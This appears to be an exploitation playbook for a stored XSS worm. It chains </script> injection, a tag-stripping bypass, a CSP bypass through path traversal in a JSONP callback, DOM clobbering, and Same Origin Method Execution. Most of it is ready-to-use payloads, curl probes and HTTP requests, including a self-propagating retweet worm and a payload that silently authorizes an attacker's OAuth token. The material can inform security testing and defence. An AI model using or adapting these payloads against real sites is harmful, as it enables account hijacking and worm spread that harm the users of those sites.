# Stored XSS via Embedded Script Block Injection: CSP Bypass with JSONP Path Traversal, DOM Clobbering, and SOME for Wormable Propagation

## Overview

User-controlled data reflected inside `<script type="...">` tag — `</script>` injection terminates block regardless of `type`. Combined w/ CSP bypass via JSONP endpoint on CSP-whitelisted subdomain (using path-traversal in `callback` for property-access chains) and DOM clobbering → arbitrary DOM method invocation via Same Origin Method Execution (SOME). Result: self-propagating stored XSS worm.

## Indicators of Vulnerability

- User input stored/rendered inside `<script type="...">` regardless of non-standard `type`
- App CSP includes wildcard subdomain (`*.example.com`) w/ subdomain hosting JSONP accepting `callback`
- JSONP `callback` permits forward-slash
- App has intent-style endpoints (`/intent/retweet`, `/oauth/authorize`) performing state-changing actions when form submitted
- HTML tag stripping confused by malformed/nested tags

## Exploitation Methodology

1. **Identify `</script>` injection:**
   ```
   </script><b>PROBE</b>
   ```
 Bold text renders = injection confirmed.

2. **Bypass HTML tag stripping:**
   ```
   <</<x>/script/test000><</</x><x>svg onload=alert()></><script>1<\x>2
   ```
 After stripping: `</script/test000><svg onload=alert()>`

3. **Find JSONP endpoint on CSP-whitelisted subdomain:**
   ```bash
   curl -sI "https://target.example.com/" | grep -i content-security-policy
   curl -s "https://syndication.target.example.com/timeline/profile?callback=test"
   # Response: /**/test({...}); → JSONP confirmed
   ```

4. **Test path traversal in callback:**
   ```bash
   curl -s "https://syndication.target.example.com/timeline/profile?callback=__prefix/alert;user_id=1"
   # Response: /**/__prefix/alert({...}); — unescaped slashes = injectable
   ```
 JS executes `__prefix/alert(data)` as division expression — invokes `alert()` as side effect.

5. **DOM clobbering — satisfy callback prefix:**
   ```html
   <iframe id=__twttr src=/intent/retweet?tweet_id=TARGET_TWEET_ID></iframe>
   <!-- window.__twttr resolves to iframe element -->
   ```

6. **SOME chain to invoke intent actions:**
   ```
   callback=__twttr/frames[0].retweet_btn_form.submit
   # JS: (iframeElement / frames[0].retweet_btn_form.submit)(data)
   # = frames[0].retweet_btn_form.submit called as side effect of division
   ```

7. **Worm payload:**
   ```
   <</x>/script><iframe id=__twttr src=/intent/retweet?tweet_id=WORM_TWEET_ID></iframe>
   <script src=//syndication.target.example.com/timeline/profile?callback=__twttr/alert;user_id=12></script>
   <script src=//syndication.target.example.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12>
   ```
 First JSONP: triggers `alert()` as synchronous pause to allow iframe to load. Second JSONP: submits retweet.

8. **Escalate to silent OAuth authorization:**
   ```html
   </script><iframe src=/oauth/authorize?oauth_token=ATTACKER_TOKEN></iframe>
   </script><script id=__twttr src=//syndication.target.example.com/tweets.json
     ?callback=__twttr/parent.frames[0].oauth_form.submit;ids=20></script>
   ```

## Example Requests and Responses

### Stored Payload Submission

```http
POST /api/messages/new HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "text": "<</x>/script><iframe id=__twttr src=/intent/retweet?tweet_id=123456></iframe><script src=//syndication.target.example.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12>"
}
```

### JSONP Endpoint Response

```http
HTTP/1.1 200 OK
Content-Type: application/javascript

/**/__twttr/frames[0].retweet_btn_form.submit({"headers":{"status":200},"body":"[...]"});
```

### Tag-Stripping Bypass Fuzzing

```
<</<x>/script/test000><</</x><x>svg onload=alert()></><script>1<\x>2
→ </script/test000><svg onload=alert()>
```

## Validation

**CONFIRM** — Inject `</script><b>PROBE_MARKER</b>` in stored text field. View as another user — bold renders = confirmed.

```bash
curl -s "https://syndication.target.example.com/timeline/profile?callback=__twttr/alert;user_id=1"
# Confirm: __twttr/alert({...}); with unescaped slashes
```

## Key Takeaways

- HTML parsers terminate `<script>` on any `</script` sequence — `type` attribute irrelevant.
- JSONP endpoints on CSP-whitelisted subdomains allowing `/` in callback = CSP-compliant script load invoking arbitrary DOM methods.
- DOM clobbering (element `id` attrs matching expected global variable names) is prerequisite-free way to satisfy callback prefix requirements.
- SOME allows form submissions w/o arbitrary JS eval — enables state-changing actions (retweets, OAuth authorizations).
- Worm propagation achievable when stored XSS triggers resharing — single payload spreads to every viewer.
